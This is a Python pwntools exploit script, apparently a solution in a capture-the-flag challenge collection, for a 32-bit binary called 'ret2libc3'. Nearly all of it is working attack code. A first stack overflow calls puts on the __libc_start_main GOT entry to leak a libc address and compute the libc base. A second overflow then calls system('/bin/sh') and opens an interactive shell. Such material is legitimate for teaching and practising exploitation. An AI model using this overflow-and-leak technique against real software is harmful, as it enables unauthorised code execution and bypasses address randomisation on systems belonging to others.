#!/usr/bin/env python3
"""ret2libc3 -- leak libc, then ret2libc with the leaked base.

The binary has neither ``system`` nor ``/bin/sh``.  We therefore:

1. overflow ``main``'s return address with ``puts@plt(__libc_start_main@got)``
   followed by ``main``, so the program prints the runtime address of
   ``__libc_start_main`` and then starts over;
2. compute ``libc_base = leak - libc.symbols['__libc_start_main']``;
3. send a second overflow that calls ``system("/bin/sh")`` with the addresses
   derived from that base.

This is the standard two-round ret2libc: the first round leaks, the second
round executes.  ``__libc_start_main@got`` is used instead of ``puts@got``
because it is guaranteed to be resolved during process startup (the banner is
printed with ``puts``/``printf`` but lazy binding order is compiler dependent).
"""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from pwn import flat, p32, u32  # noqa: E402

from common import pwnkit, targets  # noqa: E402

NAME = "ret2libc3"
T = targets.CHALLENGES[NAME]
BIN = targets.binary(NAME)
LIBC = targets.libc_offsets()

#: printed by printf() right before the vulnerable gets()
PROMPT = b"Can you find it !?"


def build_stage1() -> bytes:
    """puts(__libc_start_main@got) ; return to main."""
    return flat(
        b"A" * T["offset"],
        p32(T["puts_plt"]), p32(T["main"]), p32(T["libc_start_main_got"]),
    )


def build_stage2(libc_base: int) -> bytes:
    return flat(
        b"A" * T["offset_stage2"],
        p32(libc_base + LIBC["system"]), p32(0), p32(libc_base + LIBC["bin_sh"]),
    )


def libc_base_from_leak(leak: int) -> int:
    base = leak - LIBC["__libc_start_main"]
    if base & 0xFFF:
        raise ValueError(f"leak {leak:#x} does not yield a page-aligned libc base ({base:#x})")
    return base


def parse_leak(data: bytes) -> int:
    """Extract the 4 leaked bytes that follow the prompt."""
    idx = data.find(PROMPT)
    if idx < 0:
        raise ValueError("prompt not found in output")
    start = idx + len(PROMPT)
    if len(data) < start + 4:
        raise ValueError("not enough bytes after the prompt")
    return u32(data[start:start + 4])


def exploit(io) -> None:
    io.recvuntil(PROMPT)
    io.sendline(build_stage1())
    leak = u32(io.recv(4))
    base = libc_base_from_leak(leak)
    io.success(f"__libc_start_main = {leak:#x}  ->  libc base = {base:#x}")
    io.sendline(build_stage2(base))
    io.interactive()


def main() -> int:
    args = pwnkit.parse_args()
    elf = pwnkit.prepare(BIN, args)
    targets.assert_target(NAME, elf)
    if args.payload_out:
        pwnkit.dump_payload(args.payload_out, build_stage1())
        return 0
    exploit(pwnkit.start(BIN, args))
    return 0


if __name__ == "__main__":
    sys.exit(main())
